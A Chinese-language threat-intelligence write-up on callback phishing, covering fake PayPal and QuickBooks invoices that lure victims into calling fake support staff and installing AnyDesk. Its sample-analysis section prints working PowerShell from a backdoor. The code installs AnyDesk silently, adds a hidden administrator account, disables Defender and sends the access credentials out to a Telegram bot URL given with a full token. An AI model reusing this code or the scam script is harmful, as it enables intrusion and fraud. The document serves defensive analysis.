# [事件] PayPal与QuickBooks高额账单邮件界面恐吓致电假客服诱装AnyDesk远控

* **攻击类型**：回调钓鱼（Callback Phishing / Telephone-Oriented Attack Delivery, TOAD / BazarCall 演进生态）· 无链接无恶意载荷发票邮件引流 + 受害者主动外呼假客服话术操控 + 正版商业远控工具（RMM）滥用与无人值守后门植入
* **活跃时间与地区**：2020 年由 BazarCall 行动首创并延续至 2025–2026 年（本地关联 PowerShell 武器化 AnyDesk 样本捕获于 2025 年 8 月） · 全球范围针对欧美企业与个人消费者 · 定量披露：Sekoia 勒索软件威胁情报研究显示，**2022 年第二季度较 2021 年第一季度**勒索团伙使用回调钓鱼作为初始入口的比例激增约 **625%**；典型 QuickBooks 假账单附件案例在 VirusTotal 上曾创下 **63 款杀毒引擎全部零检出（0/63）**的绕过记录
* **涉事软件与样本**：
  * **高频冒充品牌**：`PayPal`、`QuickBooks`（财务软件）、`Microsoft`、`Norton LifeLock`、`DocuSign`、`Best Buy Geek Squad`
  * **滥用正版远程控制与监控（RMM）工具**：`AnyDesk`、`GoTo`、`SimpleHelp`（早期 BazarCall 阶段投递 `BazarLoader` / `BazarBackdoor`）
  * **涉案勒索/威胁团伙**：`BazarCall`、`Ryuk`、`Conti` 及其 2022 年解散后的分支团伙 `Luna Moth`（又名 `Silent Ransom Group`）、`Quantum`、`Royal`（`Zeon`）、`3AM`
  * **通联基础设施**：1–2 天快速轮换的匿名 VoIP 电话号码、借用合法文档平台生成的无害 PDF 发票附件、AI 语音克隆工具
  * **关联本地实测样本（已落盘归档）**：`AnydeskBackdoor.ps1`（SHA-256：`6f9d22b46c85dd1b555c71a7e5343057da63778378faffca5775ee34b1e9ae69`，加密归档 SHA-256：`dfb20ebcb5f1e7bcab9cdb6e89c245a67041cd625433dd258c85e4414b81b925`，`3,338` 字节明文 PowerShell，2025-08-14 捕获；外联 URL：`http://download.anydesk.com/AnyDesk.exe`、`http://icanhazip.com`、`https://api.telegram.org/bot7138030645:AAH8l0xFVGPODSR2SZYq1GyUYbAXyUj6bLM/sendMessage?parse_mode=HTML&chat_id=500636708...`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：高额账单 / 自动续费纯文本邮件（或无害 PDF）绕过网关投递

* **行为序列与强迫交互**：
  1. 攻击者将投递链故意拆分为“邮件引流 + 电话执行”双通道：向个人用户或企业高管/员工邮箱发送仿冒 `PayPal`、`QuickBooks`、`Norton LifeLock`、`Microsoft`、`DocuSign` 或 `Best Buy Geek Squad` 的常规账单/安全通知邮件（部分变体通过短信投递，或把诈骗电话植入论坛、虚假名录及搜索引擎结果）。
  2. 邮件主题围绕“即将自动续费的高额订阅”“一笔未识别的异常大额消费发票”或“防病毒/欺诈告警”制造紧迫感，但**正文刻意不包含任何恶意 URL 链接或恶意可执行附件**，仅留下一串可供联系的 VoIP 客服电话号码（部分战役附带借合法文档平台生成的无毒 PDF 发票用于承载电话号码）。
  3. 由于邮件载体本身无恶意特征（例如 Sekoia 引述的一起安全高管案例中，仿冒 QuickBooks 邮件所附发票文件通过了全部 **63 款杀毒引擎**检测且无一报毒），邮件安全网关与沙箱全部放行，通知直接呈现在收件箱中。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（Sekoia 披露邮件界面核心诱骗口径）】**
> * 冒充受信任品牌发送看似日常的账单或账户通知，告知收件人某项订阅服务即将自动续费、存在一笔未识别消费的发票或账户异常欺诈告警，要求收件人致电邮件内附带的客服电话号码 `"for help"`（寻求帮助）或 `"to cancel"`（取消扣款/订阅）。

#### 阶段 2：受害者主动致电假客服中心与跨平台临场话术诱导

* **行为序列与强迫交互**：
  1. 与传统攻击者主动拨打的语音钓鱼（Vishing）不同，TOAD 模式利用**主动权反转心理**：受害者看到高额扣款通知产生恐慌后，由**受害者自己拨打**账单上的 VoIP 号码，因此主观认定这是一次合法、自愿的售后求助，戒心大幅下降。
  2. 电话接通后，来自专门搭建的虚假呼叫中心的话务员（近年来部分团伙亦引入 AI 语音克隆技术以增强可信度或冒充特定人员）按照所冒充品牌的定制脚本应答，实时打消受害者疑虑，并针对不同目标动态切换方案。
  3. 例如在 Sekoia 记录的典型安全高管实测案例中，假客服在通话中引导受害者下载安装远程协助软件以“处理/取消” QuickBooks 账单；当受害者告知自己使用的是 Mac 电脑时，假客服立即临场切换适配 macOS 的另一款远程控制工具继续推进。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（Sekoia 披露假客服通话引导口径）】**
> * 冒充对应品牌客服代表按脚本应答，个性化回应受害者异议并施加紧迫感与权威感，逐步口头指引受害者念出一次性动态验证码（OTP）、确认账号凭据或支付信息，或者下载并安装 `AnyDesk`、`GoTo`、`SimpleHelp` 等远程访问/RMM 工具（如目标使用 Mac 则临场改口引导安装对应的 macOS 远控工具）。

#### 阶段 3：诱装 AnyDesk 等正版商业 RMM 软件并交出桌面控制权

* **行为序列与强迫交互**：
  1. 受害者按照通话中的“退款/取消订阅专员”口头指引，前往官方站点或指定通道下载并安装 `AnyDesk`、`GoTo` 或 `SimpleHelp` 等合法签名的商业 RMM 工具，或输入连接码/允许远程接管请求。
  2. 在配合自动化脚本落地的武器化场景中（如本地实测 `AnydeskBackdoor.ps1`），攻击载荷可直接从 `download.anydesk.com` 拉取官方 `AnyDesk.exe` 静默部署至 `C:\ProgramData\AnyDesk`，并写入随机无人值守密码与隐藏本地管理员账户，彻底绕过二进制查杀并实现持久化后门控制。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面诱骗原话（该阶段主要依赖正版软件原生安装/授权框与电话实时口头指示配合）。

#### 阶段 4：黑屏遮掩操控、网银/账户洗劫、礼品卡诈骗或勒索横向渗透

* **行为序列与强迫交互**：
  1. 远程连接建立后，攻击者直接控制受害者终端，并可触发**黑屏（blank the screen）**功能隐藏桌面上的恶意操作过程。
  2. **面向个人消费者**：诱导提供一次性验证码、盗取银行账户资金、实施虚假退款诈骗或迫使购买礼品卡支付。
  3. **面向企业目标**：窃取内网敏感数据、投放后续恶意载荷与开展横向移动，最终由 `Luna Moth`、`Quantum`、`Royal` 等勒索团伙完成数据窃取与勒索加密。
  4. VoIP 电话号码通常在使用 1–2 天后即作废轮换，切断溯源追踪。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面诱骗原话。

---

### 真实样本静态逆向与代码对抗特征

关联本地实测样本 `AnydeskBackdoor.ps1`（SHA-256：`6f9d22b46c85dd1b555c71a7e5343057da63778378faffca5775ee34b1e9ae69`，`3,338` 字节未混淆明文 PowerShell）完整还原了“合法商业 RMM 武器化无人值守后门”的底层实现逻辑：

1. **官方正版 RMM 拉取与静默无人值守配置**：
   ```powershell
   [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
   mkdir "C:\ProgramData\AnyDesk"
   $clnt = new-object System.Net.WebClient
   $url = "http://download.anydesk.com/AnyDesk.exe"
   $file = "C:\ProgramData\AnyDesk.exe"
   $clnt.DownloadFile($url,$file)
   cmd.exe /c C:\ProgramData\AnyDesk.exe --install C:\ProgramData\AnyDesk --start-with-win --silent
   cmd.exe /c echo $randompasswordanydesk | C:\ProgramData\anydesk.exe --set-password
   ```
   * 脚本生成 12 位随机字符串作为 AnyDesk 无人值守访问密码（`$randompasswordanydesk`），不依赖自定义 RAT 二进制文件，直接复用 `download.anydesk.com` 官方程序。

2. **创建多语言隐藏管理员账户与关闭 Windows Defender**：
   ```powershell
   net user $randomuser $randompasswordbackdooruser /add
   net localgroup Administrators $randomuser /ADD
   net localgroup администратор $randomuser /ADD
   net localgroup administrador $randomuser /ADD
   net localgroup administrateur $randomuser /ADD
   net user $randomuser /active:yes
   Set-LocalUser -Name $randomuser -PasswordNeverExpires $true
   reg add "HKEY_LOCAL_MACHINE\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\SpecialAccounts\Userlist" /v $randomuser /t REG_DWORD /d 0 /f
   Set-MpPreference -DisableRealtimeMonitoring $true
   Set-MpPreference -SubmitSamplesConsent NeverSend
   Set-MpPreference -MAPSReporting Disable
   ```
   * 兼容英、俄、西、法四种系统语言的管理员组名，并将新建 5 位随机用户名账户隐藏出登录界面，同时禁用 Defender 实时监控、样本提交与云端查杀（MAPS）。

3. **主机画像采集、Telegram Bot API 外传 AnyDesk ID/密码与自删除**：
   * 轮询 `C:\ProgramData\AnyDesk.exe --get-id` 获取本机连接 ID，经 `http://icanhazip.com` 获取公网 IP，并通过 `systeminfo` / `win32_logicaldisk` / `win32_processor` 提取内存、磁盘与 CPU 信息；
   * 组装 `$anydeskid`、`$randompasswordanydesk`、隐藏管理员账号 `$randomuser` 与口令 `$randompasswordbackdooruser` 及主机硬件画像，写入 `Data$serverip.txt` 并经 `https://api.telegram.org/bot7138030645:AAH8l0xFVGPODSR2SZYq1GyUYbAXyUj6bLM/sendMessage?parse_mode=HTML&chat_id=500636708...` 外传；
   * 末尾执行 `Remove-Item -Path $MyInvocation.MyCommand.Path` 销毁自身脚本痕迹。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Sekoia: Callback Phishing (PayPal / QuickBooks / AnyDesk)](https://www.sekoia.com/glossary/callback-phishing)
* **真实下载样本**：
  * `AnydeskBackdoor.ps1`（`AnyDesk-RMM-Abuse`）：SHA-256 `6f9d22b46c85dd1b555c71a7e5343057da63778378faffca5775ee34b1e9ae69` · 本地样本总库：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/AnyDesk-RMM-Abuse_6f9d22b46c85_6f9d22b46c85dd1b555c71a7e5343057da63778378faffca5775ee34b1e9ae69.zip` 与 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/AnyDesk-RMM-Abuse_6f9d22b46c85dd1b.ps1`（[本地样本分析](../../../%5B%E9%AB%98%E5%8D%B1%E6%9D%83%E9%99%90%E8%AF%B1%E5%AF%BC%5D%20Permission%20Inducement/%E5%85%B6%E4%BB%96%E5%B9%B3%E5%8F%B0%E4%B8%8E%E8%B7%A8%E7%AB%AF/%5Bsample%5D%20WinPS1_AnyDeskBackdoor_2025Aug_OfficialRMMTelegramExfil_6f9d22b4.md)）
